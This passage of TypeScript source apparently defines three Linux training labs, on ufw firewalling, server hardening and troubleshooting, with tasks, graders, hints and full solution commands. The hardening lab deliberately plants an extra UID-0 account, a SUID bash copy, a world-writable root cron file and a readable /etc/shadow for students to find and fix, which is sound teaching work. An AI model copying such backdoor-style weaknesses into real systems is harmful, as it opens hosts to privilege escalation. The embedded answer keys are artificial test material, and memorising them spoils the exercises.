        { title: 'Build the pipeline first', device: 'SOC-TOOLS', cmd: "grep 'Failed password' ~/samples/auth-sample.log | grep -o 'from [0-9.]*' | cut -d' ' -f2 | sort | uniq -c | sort -rn", body: 'Get the counting right interactively before writing the script.' },
        { title: 'Create the script', device: 'SOC-TOOLS', cmd: 'mkdir -p ~/bin && nano ~/bin/failcount.sh', body: 'Shebang, input check, the pipeline, then a while read loop to print "IP COUNT".' },
        { title: 'Make it executable', device: 'SOC-TOOLS', cmd: 'chmod +x ~/bin/failcount.sh', body: 'Then ./bin/failcount.sh ~/samples/auth-sample.log' },
        { title: 'Test the errors', device: 'SOC-TOOLS', cmd: '~/bin/failcount.sh; echo $?', body: 'Must print usage and 1. Try a missing file too.' },
      ],
      hints: ['Shebang + argument check + pipeline + while read loop.', 'bash -n FILE checks syntax; run it with the sample log and compare with the interactive pipeline.', '$# counts arguments, [ ! -f "$1" ] tests the file, >&2 writes to stderr, exit 1.', "uniq -c prints 'COUNT IP' – swap with while read n ip; do echo \"$ip $n\"; done", script],
      solution: `${path}:\n${script}\nchmod +x ${path}`,
      solve(t) {
        t = sh(t, 'srv', ['mkdir -p ~/bin', `printf '%s' ${q(script)} > ${path}`, `chmod +x ${path}`]);
        return { topo: t, answers: {}, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ LNX-013
export const LNX013: FunctionalLab = {
  meta: labById('LNX-013')!,
  canonicalSeed: 213013,
  concept: `A host firewall is the last line of defence on the server itself. ufw (uncomplicated firewall) writes iptables/nftables rules for you:
  sudo ufw default deny incoming            sudo ufw default allow outgoing
  sudo ufw allow from 10.20.0.0/24 to any port 22      (SSH only from admins)
  sudo ufw allow 80/tcp     sudo ufw allow 443/tcp
  sudo ufw insert 1 deny from 198.51.100.7             (rules are first-match – order matters)
  sudo ufw status numbered      sudo ufw delete 3      sudo ufw enable
Add the SSH allow rule BEFORE enabling a default-deny firewall on a remote server, or you lock yourself out.
nftables equivalent (for reference): nft add rule inet filter input tcp dport 22 ip saddr 10.20.0.0/24 accept`,
  takeaways: ['Default deny inbound, then allow only what is needed, from whom it is needed.', 'Rule order matters: put specific denies before broad allows.', 'Test from each client network, not just from the server itself.'],
  related: ['NET-018', 'LNX-014', 'WIN-010'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const [admin, users, srvNet] = nets(rng, 3);
    const t: Topology = { devices: [], links: [] };
    const r1 = mk(t, 'router', 'R1', 380, 90, rng, 'r1');
    const srv = linuxHost(t, 'WEB04', rng, 'srv', { ip: `${srvNet}.20`, gw: `${srvNet}.1`, x: 680, y: 260, services: [{ name: 'nginx', description: 'nginx', exec: '/usr/sbin/nginx', port: 80, proto: 'tcp', enabled: true, active: 'active' }] });
    srv.services!.push({ name: 'nginx', proto: 'tcp', port: 80, running: true }, { name: 'nginx-tls', proto: 'tcp', port: 443, running: true });
    const extra = hard(mode);
    if (extra) {
      srv.services!.push({ name: 'mysql', proto: 'tcp', port: 3306, running: true });
      srv.firewall = { enabled: false, defaultIn: 'deny', rules: [{ action: 'allow', port: 22, proto: 'tcp' }, { action: 'allow', port: 3306, proto: 'tcp' }] };
    }
    const aws = linuxHost(t, 'ADMIN-WS', rng, 'aws', { kind: 'pc', ip: `${admin}.10`, gw: `${admin}.1`, noSsh: true, x: 100, y: 260 });
    const upc = linuxHost(t, 'USER-PC', rng, 'upc', { kind: 'pc', ip: `${users}.30`, gw: `${users}.1`, noSsh: true, x: 300, y: 320 });
    const bad = mk(t, 'pc', 'KIOSK-7', 480, 340, rng, 'bad', 'linux');
    setIp(bad, `${users}.66`, 24, `${users}.1`);
    mk(t, 'switch', 'SW-USERS', 380, 250, rng, 'swu');
    link(t, 'aws', 'eth0', 'r1', G0);
    link(t, 'upc', 'eth0', 'swu', fa(1));
    link(t, 'bad', 'eth0', 'swu', fa(2));
    link(t, 'swu', 'GigabitEthernet0/1', 'r1', G1);
    link(t, 'srv', 'eth0', 'r1', G2);
    rIf(r1, G0, `${admin}.1`, 24);
    rIf(r1, G1, `${users}.1`, 24);
    rIf(r1, G2, `${srvNet}.1`, 24);
    void aws;
    void upc;
    const S = `${srvNet}.20`;
    const tasks: Task[] = [
      { id: 'on', text: 'ufw is enabled with a default deny policy for incoming traffic.', explain: 'ufw default deny incoming ; ufw enable', check: ({ topo }) => {
          const f = byId(topo, 'srv')!.firewall;
          return f?.enabled && f.defaultIn === 'deny' ? pass('Firewall on, default deny.') : failR('ufw must be enabled with default deny incoming.');
        } },
      { id: 'ssh', text: `SSH (22) works from the admin network (${admin}.0/24) and is blocked from the user network.`, explain: 'allow from ADMIN-NET to any port 22', check: ({ topo }) => {
          const a = svc(topo, 'aws', S, 'tcp', 22, true, 'WEB04 ssh from ADMIN-WS');
          return a.pass ? svc(topo, 'upc', S, 'tcp', 22, false, 'WEB04 ssh from USER-PC') : a;
        } },
      { id: 'web', text: 'HTTP (80) and HTTPS (443) work from both networks.', explain: 'allow 80/tcp and 443/tcp', check: ({ topo }) => {
          for (const [c, p] of [['upc', 80], ['upc', 443], ['aws', 443]] as const) {
            const r = svc(topo, c, S, 'tcp', p, true, `WEB04:${p}`);
            if (!r.pass) return r;
          }
          return pass('Web open.');
        } },
      { id: 'kiosk', text: `The compromised kiosk ${users}.66 cannot reach WEB04 at all – not even the web site.`, explain: 'A deny rule must come before the allow rules: ufw insert 1 deny from IP', check: ({ topo }) => svc(topo, 'bad', S, 'tcp', 80, false, 'WEB04:80 from KIOSK-7') },
      ...(extra ? [{ id: 'db', text: 'The database port 3306 is not reachable from any client network (the old rule must go).', explain: 'ufw status numbered, then ufw delete N.', check: ({ topo }: { topo: Topology }) => svc(topo, 'upc', S, 'tcp', 3306, false, 'WEB04:3306') }] : []),
      { id: 'q', text: 'Answer: which command shows the rules with their numbers (for deleting)?', explain: 'ufw status numbered', check: ({ answers }) => answerEq(answers, 'q', 'ufw status numbered', 'Command', (x) => x.trim().replace(/^sudo\s+/, '').replace(/\s+/g, ' ')) },
    ];
    const solveCmds = [...(extra ? ['sudo ufw delete 2', 'sudo ufw delete 1'] : []), 'sudo ufw default deny incoming', `sudo ufw allow from ${admin}.0/24 to any port 22`, 'sudo ufw allow 80/tcp', 'sudo ufw allow 443/tcp', `sudo ufw insert 1 deny from ${users}.66`, 'sudo ufw enable'];
    return {
      seed,
      brief: `WEB04 (${S}) has no host firewall. Requirements: SSH only from the admin network ${admin}.0/24, the web site (80/443) open to everyone, and the kiosk at ${users}.66 – which was found with malware – blocked completely.${extra ? ' Someone already added rules (including one that exposes MySQL) but never enabled ufw.' : ''}`,
      summary: `${admin}/${users}`,
      topology: t,
      tasks,
      answers: [{ id: 'q', label: 'Command listing numbered rules' }],
      examMinutes: 20,
      consoleDevices: ['srv', 'aws', 'upc'],
      guided: [
        { title: 'Current state', device: 'WEB04', cmd: 'sudo ufw status verbose', body: extra ? 'Inactive – but rules exist. sudo ufw status numbered shows them only when active; read them in the brief.' : 'Inactive.' },
        { title: 'SSH from admins first', device: 'WEB04', cmd: `sudo ufw allow from ${admin}.0/24 to any port 22`, body: 'Then sudo ufw default deny incoming.' },
        { title: 'Web', device: 'WEB04', cmd: 'sudo ufw allow 80/tcp', body: 'and 443/tcp.' },
        { title: 'Block the kiosk first in order', device: 'WEB04', cmd: `sudo ufw insert 1 deny from ${users}.66`, body: 'Then sudo ufw enable and sudo ufw status numbered.' },
        { title: 'Test from clients', device: 'USER-PC', cmd: `nc -zv ${S} 22`, body: 'Must fail; curl http://… must work. From ADMIN-WS nc -zv … 22 must succeed.' },
      ],
      hints: ['default deny, specific allows, deny for the kiosk at the top, then enable.', 'sudo ufw status numbered; test with nc -zv and curl from each client.', `Admin net ${admin}.0/24, kiosk ${users}.66${extra ? ', remove the existing allow 22 (anyone) and allow 3306' : ''}.`, 'ufw allow from NET to any port 22 ; ufw allow 80/tcp ; ufw insert 1 deny from IP ; ufw enable', `${solveCmds.join('\n')}\nufw status numbered`],
      solution: solveCmds.join('\n') + '\nNumbered list: ufw status numbered',
      solve(t) {
        t = sh(t, 'srv', solveCmds);
        return { topo: t, answers: { q: 'ufw status numbered' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ LNX-014
const CATS = ['SSH', 'Firewall', 'Services', 'Accounts', 'Files'] as const;
export const LNX014: FunctionalLab = {
  meta: labById('LNX-014')!,
  canonicalSeed: 214014,
  concept: `Hardening = reduce attack surface and enforce a baseline (CIS Benchmarks, vendor guides). A practical checklist:
• SSH: PermitRootLogin no, PasswordAuthentication no (keys only), PermitEmptyPasswords no
• Firewall: default deny incoming, allow only required services
• Services: remove or disable what is not needed (telnet, FTP, …)
• Accounts: only root has UID 0; no empty passwords; password aging (PASS_MAX_DAYS in /etc/login.defs)
• Files: /etc/shadow not world-readable (640 root:shadow), no world-writable files, no unexpected SUID binaries
Audit tools such as Lynis (sudo apt install lynis; sudo lynis audit system) score the system and list warnings.
Always re-test the business service after hardening.`,
  takeaways: ['Work through categories: access, network, services, accounts, files.', 'Audit before and after – measure the improvement.', 'Hardening must not break the service the server exists for.'],
  related: ['LNX-007', 'LNX-013', 'LNX-015', 'WIN-014'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const [lan] = nets(rng, 1);
    const t: Topology = { devices: [], links: [] };
    const toor = rng.pick(['toor', 'sysbackup', 'maint']);
    const empty = rng.pick(['guest', 'temp', 'kiosk']);
    const srv = linuxHost(t, 'WEB05', rng, 'srv', { ip: `${lan}.20`, x: 520, y: 200, users: [{ name: 'student', groups: ['sudo', 'adm'] }, { name: empty, pw: 'none' }], services: [{ name: 'nginx', description: 'nginx', exec: '/usr/sbin/nginx', port: 80, proto: 'tcp', enabled: true, active: 'active' }, { name: 'vsftpd', description: 'vsftpd FTP server', exec: '/usr/sbin/vsftpd', port: 21, proto: 'tcp', enabled: true, active: 'active' }] });
    srv.services!.push({ name: 'nginx', proto: 'tcp', port: 80, running: true }, { name: 'vsftpd', proto: 'tcp', port: 21, running: true });
    const s = srv.sys!;
    s.users.push({ name: toor, uid: 0, gid: 0, home: '/root', shell: '/bin/bash', pw: 'set' });
    s.installed.push('vsftpd');
    fileAt(s, '/etc/cron.d/backup', '0 1 * * * root /usr/local/bin/backup\n', 0o666);
    fileAt(s, '/usr/local/bin/bash2', '(simulated binary bash2)', 0o4755);
    const ws = linuxHost(t, 'ADMIN-WS', rng, 'ws', { kind: 'pc', ip: `${lan}.10`, noSsh: true, x: 120, y: 200 });
    mk(t, 'switch', 'SW1', 320, 120, rng, 'sw1');
    link(t, 'ws', 'eth0', 'sw1', fa(1));
    link(t, 'srv', 'eth0', 'sw1', fa(2));
    // admin key already deployed – passwords can be turned off safely
    const pub = `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI${btoa(`student@ADMIN-WS`).replace(/=/g, '')} student@ADMIN-WS`;
    fileAt(ws.sys!, '/home/student/.ssh/id_ed25519.pub', pub + '\n', 0o644, 'student', 'student');
    fileAt(ws.sys!, '/home/student/.ssh/id_ed25519', '-----BEGIN OPENSSH PRIVATE KEY-----\n(simulated)\n-----END OPENSSH PRIVATE KEY-----\n', 0o600, 'student', 'student');
    Object.assign(ws.sys!.fs['/home/student/.ssh'], { mode: 0o700, uid: 1000, gid: 1000 });
    fileAt(s, '/home/student/.ssh/authorized_keys', pub + '\n', 0o600, 'student', 'student');
    Object.assign(s.fs['/home/student/.ssh'], { mode: 0o700, uid: 1000, gid: 1000 });
    s.fs['/etc/shadow'] = { t: 'f', mode: 0o644, uid: 0, gid: 42, c: '', m: s.clock };
    const strict = hard(mode);
    const findings = (topo: Topology) => auditFindings(sysIn(topo, 'srv'), byId(topo, 'srv')!);
    const cat = (c: string) => (topo: Topology) => {
      const f = findings(topo).filter((x) => x.startsWith(c));
      return f.length ? failR(f.join('; ')) : pass(`${c}: no findings.`);
    };
    const tasks: Task[] = [
      { id: 'ssh', text: 'SSH: no root login, no passwords (key only), no empty passwords – and sshd still running.', explain: 'Admin keys are already deployed, so passwords can be disabled.', check: ({ topo }) => {
          const r = cat('SSH')(topo);
          if (!r.pass) return r;
          return sysIn(topo, 'srv').units.find((u) => u.name === 'ssh')?.active === 'active' ? pass('SSH hardened and running.') : failR('ssh service is not running.');
        } },
      { id: 'fw', text: `Firewall: ufw enabled, default deny incoming; allow SSH${strict ? ' only from ' + lan + '.0/24' : ''} and HTTP.`, explain: 'ufw allow …, ufw default deny incoming, ufw enable', check: ({ topo }) => cat('Firewall')(topo) },
      { id: 'svc', text: 'Services: the FTP server is removed or stopped and disabled.', explain: 'sudo apt remove vsftpd (or systemctl disable --now vsftpd).', check: ({ topo }) => cat('Services')(topo) },
      { id: 'acct', text: 'Accounts: only root has UID 0, no account has an empty password, and passwords expire after at most 90 days (PASS_MAX_DAYS).', explain: 'awk -F: \'$3 == 0\' /etc/passwd; passwd -l; /etc/login.defs', check: ({ topo }) => {
          const r = cat('Accounts')(topo);
          if (!r.pass) return r;
          const max = Number((sysIn(topo, 'srv').fs['/etc/login.defs']?.c ?? '').match(/^PASS_MAX_DAYS\s+(\d+)/m)?.[1] ?? 99999);
          return max <= 90 ? pass('Accounts hardened.') : failR(`PASS_MAX_DAYS is ${max}.`);
        } },
      { id: 'files', text: 'Files: /etc/shadow not world-readable, no world-writable files, no unexpected SUID binaries.', explain: 'find / -perm -o+w -type f ; find / -perm -4000 -type f', check: ({ topo }) => cat('Files')(topo) },
      { id: 'web', text: 'The web site still works from ADMIN-WS, and student can still log in with the admin key.', explain: 'Always re-test the service.', check: ({ topo }) => svc(topo, 'ws', `${lan}.20`, 'tcp', 80, true, 'WEB05:80') },
      ...(strict ? [{ id: 'sshnet', text: `SSH is reachable only from ${lan}.0/24 (rule restricted by source).`, explain: 'ufw allow from NET to any port 22', check: ({ topo }: { topo: Topology }) => {
          const f = byId(topo, 'srv')!.firewall;
          return f && !hostFirewallAllows(f, '203.0.113.50', { proto: 'tcp', dport: 22 }).allow && hostFirewallAllows(f, `${lan}.10`, { proto: 'tcp', dport: 22 }).allow ? pass('SSH limited to the admin network.') : failR('SSH must be allowed only from the admin network.');
        } }] : []),
    ];
    const solveCmds = [
      "sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/; s/^PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config",
      'sudo sshd -t', 'sudo systemctl restart ssh',
      strict ? `sudo ufw allow from ${lan}.0/24 to any port 22` : 'sudo ufw allow 22/tcp', 'sudo ufw allow 80/tcp', 'sudo ufw default deny incoming', 'sudo ufw enable',
      'sudo apt remove vsftpd',
      `sudo userdel ${toor}`, `sudo passwd -l ${empty}`,
      "sudo sed -i 's/^PASS_MAX_DAYS.*/PASS_MAX_DAYS\t90/' /etc/login.defs",
      'sudo chmod 640 /etc/shadow', 'sudo chmod 644 /etc/cron.d/backup', 'sudo chmod u-s /usr/local/bin/bash2',
    ];
    return {
      seed,
      brief: `WEB05 (${lan}.20) failed its security review. Harden it to the baseline in the tasks (SSH, firewall, services, accounts, files) while keeping the web site and admin key access working. Tip: sudo apt install lynis and sudo lynis audit system list what is left.${strict ? ' Policy also requires SSH to be reachable only from the admin network.' : ''}`,
      summary: `${toor}/${empty}`,
      topology: t,
      tasks,
      answers: [],
      examMinutes: 45,
      guided: [
        { title: 'Audit first', device: 'WEB05', cmd: 'sudo apt install lynis', body: 'then sudo lynis audit system – note every warning.' },
        { title: 'SSH', device: 'WEB05', cmd: 'sudo nano /etc/ssh/sshd_config', body: 'PermitRootLogin no, PasswordAuthentication no; sudo sshd -t; sudo systemctl restart ssh.' },
        { title: 'Firewall and services', device: 'WEB05', cmd: 'sudo ufw allow 22/tcp', body: 'allow 80/tcp, default deny incoming, enable. Then sudo apt remove vsftpd.' },
        { title: 'Accounts', device: 'WEB05', cmd: "awk -F: '$3 == 0' /etc/passwd", body: `Remove the extra UID-0 account, lock accounts without passwords (sudo passwd -S NAME), set PASS_MAX_DAYS 90 in /etc/login.defs.` },
        { title: 'Files', device: 'WEB05', cmd: 'sudo find / -perm -4000 -type f', body: 'Also find / -perm -o+w -type f and ls -l /etc/shadow. Fix with chmod.' },
        { title: 'Re-audit and test', device: 'ADMIN-WS', cmd: `curl http://${lan}.20`, body: `And ssh student@${lan}.20 (key login).` },
      ],
      hints: ['Five categories – go one by one and re-run lynis after each.', 'sudo lynis audit system lists every remaining warning.', `UID-0 account: ${toor}; empty password: ${empty}; files: /etc/shadow, /etc/cron.d/backup, /usr/local/bin/bash2.`, 'sed -i on sshd_config and login.defs ; ufw … ; apt remove vsftpd ; userdel ; passwd -l ; chmod', solveCmds.join('\n')],
      solution: solveCmds.join('\n'),
      solve(t) {
        t = sh(t, 'srv', solveCmds);
        return { topo: t, answers: {}, events: [] };
      },
    };
  },
};
void CATS;

// ------------------------------------------------------------------ LNX-015
type LxFault = 'unit' | 'perm' | 'fw' | 'sudoers' | 'sshd';
const LX_LABEL: Record<LxFault, string> = {
  unit: 'App service start script not executable',
  perm: 'Upload directory not writable by the service account',
  fw: 'Firewall blocks the web port',
  sudoers: 'Syntax error in a sudoers file breaks sudo',
  sshd: 'Invalid sshd_config stops SSH',
};
export const LNX015: FunctionalLab = {
  meta: labById('LNX-015')!,
  canonicalSeed: 215015,
  concept: `Troubleshooting a Linux server, systematically:
1. Reproduce from the client (curl, ssh) and note the exact error.
2. Service state: systemctl status / list-units --failed, journalctl -u NAME -p err
3. Configuration tests: sshd -t, visudo -c, nginx -t (where available)
4. Permissions: which user does the service run as (User= in the unit)? ls -l the paths it needs; sudo -u USER touch …
5. Network: ss -tlnp (listening?), ufw status (allowed?)
If sudo itself is broken (a bad sudoers file) you need another way to root: su - with the root password, a recovery shell, or the console.
Change one thing at a time and re-test.`,
  takeaways: ['Let the error messages and logs lead you.', 'Test configs before restarting services.', 'Document each root cause and its fix.'],
  related: ['LNX-008', 'LNX-013', 'LNX-014'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const [lan] = nets(rng, 1);
    const all: LxFault[] = ['unit', 'perm', 'fw', 'sudoers', 'sshd'];
    const n = { guided: 2, practice: 3, challenge: 4, exam: 5 }[mode];
    const faults = rng.shuffle(all).slice(0, n).sort((a, b) => all.indexOf(a) - all.indexOf(b));
    const f = (x: LxFault) => faults.includes(x);
    const t: Topology = { devices: [], links: [] };
    const app = 'gallery';
    const srv = linuxHost(t, 'APP05', rng, 'srv', { ip: `${lan}.20`, x: 520, y: 200 });
    const s = srv.sys!;
    s.users.find((u) => u.name === 'root')!.pw = 'set';
    fileAt(s, `/opt/${app}/run.sh`, `#!/bin/bash\nexec /opt/${app}/server --port 80 --uploads /var/www/${app}/uploads\n`, f('unit') ? 0o644 : 0o755);
    fileAt(s, `/etc/systemd/system/${app}.service`, `[Unit]\nDescription=${app} web app\n\n[Service]\nExecStart=/opt/${app}/run.sh\nUser=www-data\n\n[Install]\nWantedBy=multi-user.target\n`);
    fileAt(s, `/var/www/${app}/uploads/.keep`, '', 0o644, 'www-data', 'www-data');
    Object.assign(s.fs[`/var/www/${app}/uploads`], f('perm') ? { mode: 0o755, uid: 0, gid: 0 } : { mode: 0o755, uid: 33, gid: 33 });
    s.units.push({ name: app, description: `${app} web app`, exec: `/opt/${app}/run.sh`, user: 'www-data', port: 80, proto: 'tcp', enabled: true, active: f('unit') ? 'failed' : 'active' });
    if (f('unit')) s.journal.push({ t: s.clock, unit: app, prio: 3, msg: `Failed to execute /opt/${app}/run.sh: Permission denied` });
    srv.services!.push({ name: app, proto: 'tcp', port: 80, running: !f('unit') });
    srv.firewall = { enabled: true, defaultIn: 'deny', rules: [{ action: 'allow', port: 22, proto: 'tcp' }, ...(f('fw') ? [] : [{ action: 'allow' as const, port: 80, proto: 'tcp' as const }])] };
    if (f('sudoers')) fileAt(s, '/etc/sudoers.d/90-gallery', `# deploy user may restart the app\ndeploy ALL=(root) NOPASSWD /usr/bin/systemctl restart ${app}\n`, 0o440);
    else fileAt(s, '/etc/sudoers.d/90-gallery', `# deploy user may restart the app\ndeploy ALL=(root) NOPASSWD: /usr/bin/systemctl restart ${app}\n`, 0o440);
    if (f('sshd')) {
      s.fs['/etc/ssh/sshd_config'].c = s.fs['/etc/ssh/sshd_config'].c!.replace('PasswordAuthentication yes', 'PasswordAuthenticaton no');
      s.units.find((u) => u.name === 'ssh')!.active = 'failed';
      srv.services!.find((x) => x.name === 'ssh')!.running = false;
      s.journal.push({ t: s.clock + 2000, unit: 'ssh', prio: 3, msg: '/etc/ssh/sshd_config: line 6: Bad configuration option: PasswordAuthenticaton' });
    }
    s.procs = s.procs.filter((p) => p.unit !== 'ssh' || !f('sshd'));
    linuxHost(t, 'CLIENT', rng, 'cl', { kind: 'pc', ip: `${lan}.50`, noSsh: true, x: 120, y: 200 });
    mk(t, 'switch', 'SW1', 320, 120, rng, 'sw1');
    link(t, 'cl', 'eth0', 'sw1', fa(1));
    link(t, 'srv', 'eth0', 'sw1', fa(2));
    const tasks: Task[] = [
      { id: 'web', text: `The ${app} site is reachable from CLIENT on port 80.`, explain: 'Service running and firewall open.', check: ({ topo }) => svc(topo, 'cl', `${lan}.20`, 'tcp', 80, true, `${app} on APP05:80`) },
      { id: 'upload', text: `The service account (www-data) can write to /var/www/${app}/uploads – without making it world-writable.`, explain: 'chown www-data (or group + g+w), not chmod 777.', check: ({ topo }) => {
          const n = nodeOf(topo, 'srv', `/var/www/${app}/uploads`)!;
          if (n.mode & 0o002) return failR('uploads is world-writable – too permissive.');
          const o = ownerOf(topo, 'srv', n);
          const ok2 = (o.user === 'www-data' && n.mode & 0o200) || (o.group === 'www-data' && n.mode & 0o020);
          return ok2 ? pass('www-data can write uploads.') : failR('www-data cannot write to uploads.');
        } },
      { id: 'ssh', text: 'SSH is running again.', explain: 'sshd -t shows the bad line.', check: ({ topo }) => (sysIn(topo, 'srv').units.find((u) => u.name === 'ssh')?.active === 'active' ? pass('SSH running.') : failR('ssh service is not active.')) },
      { id: 'sudo', text: 'sudo works again (all sudoers files valid) and deploy can still restart the app.', explain: 'visudo -c finds the broken file; the NOPASSWD tag needs a colon.', check: ({ topo }) => {
          const r = sudoRules(sysIn(topo, 'srv'));
          if (r.errors.length) return failR(r.errors[0]);
          return r.rules.some((x) => x.who === 'deploy' && x.cmds.includes(`/usr/bin/systemctl restart ${app}`)) ? pass('sudo healthy.') : failR('The deploy rule is missing.');
        } },
      { id: 'causes', text: `Record the ${faults.length} root causes.`, explain: 'Documentation is part of the fix.', check: ({ answers }) => causesCheck(answers, faults.length, faults.map((x) => LX_LABEL[x])) },
    ];
    const solveCmds = [
      ...(f('sudoers') || f('sshd') ? ['su -'] : ['sudo -i']),
      ...(f('sudoers') ? [`sed -i 's/NOPASSWD \\//NOPASSWD: \\//' /etc/sudoers.d/90-gallery`] : []),
      ...(f('sshd') ? ["sed -i 's/PasswordAuthenticaton/PasswordAuthentication/' /etc/ssh/sshd_config", 'systemctl restart ssh'] : []),
      ...(f('unit') ? [`chmod 755 /opt/${app}/run.sh`, `systemctl restart ${app}`] : []),
      ...(f('perm') ? [`chown www-data:www-data /var/www/${app}/uploads`] : []),
      ...(f('fw') ? ['ufw allow 80/tcp'] : []),
      'exit',
    ];
    return {
      seed,
      brief: `After a "quick maintenance window" on APP05 (${lan}.20), several things are broken: users report the ${app} site is down or cannot accept uploads, and admins report problems with remote access and sudo. Find and fix every fault, then document the causes. The root password is known for emergencies (su -).`,
      summary: faults.join('+'),
      topology: t,
      tasks,
      answers: faults.map((_, i) => ({ id: `cause${i}`, label: `Root cause ${i + 1}`, options: all.map((x) => LX_LABEL[x]) })),
      examMinutes: 45,
      consoleDevices: ['srv', 'cl'],
      guided: [
        { title: 'Reproduce', device: 'CLIENT', cmd: `curl http://${lan}.20`, body: `And nc -zv ${lan}.20 22.` },
        { title: 'Get root', device: 'APP05', cmd: 'sudo -i', body: 'If sudo itself errors out, use su - (root password is known in this lab).' },
        { title: 'Services', device: 'APP05', cmd: 'systemctl list-units --failed', body: `journalctl -p err shows why; sshd -t and visudo -c test configs.` },
        { title: 'Permissions', device: 'APP05', cmd: `ls -ld /var/www/${app}/uploads`, body: `The app runs as www-data (systemctl cat ${app}).` },
        { title: 'Firewall', device: 'APP05', cmd: 'ufw status', body: 'Is port 80 allowed?' },
      ],
      hints: ['Five areas to check: app service, upload permissions, firewall, sudoers, sshd.', 'systemctl list-units --failed ; journalctl -p err ; visudo -c ; sshd -t ; ufw status ; ls -ld', `Faults present: ${faults.length}.`, faults.map((x) => ({ unit: `chmod 755 /opt/${app}/run.sh ; systemctl restart ${app}`, perm: `chown www-data:www-data /var/www/${app}/uploads`, fw: 'ufw allow 80/tcp', sudoers: 'fix "NOPASSWD" → "NOPASSWD:" in /etc/sudoers.d/90-gallery (as root via su -)', sshd: 'fix the misspelt PasswordAuthentication in sshd_config, then systemctl restart ssh' })[x]).join('\n'), `${solveCmds.join('\n')}\nCauses: ${faults.map((x) => LX_LABEL[x]).join('; ')}`],
      solution: `Faults: ${faults.map((x) => LX_LABEL[x]).join('; ')}.\n${solveCmds.join('\n')}`,
      solve(t) {
        t = sh(t, 'srv', solveCmds);
        return { topo: t, answers: Object.fromEntries(faults.map((x, i) => [`cause${i}`, LX_LABEL[x]])), events: [] };
      },
    };
  },
};

export { writeAsRoot, G0 };
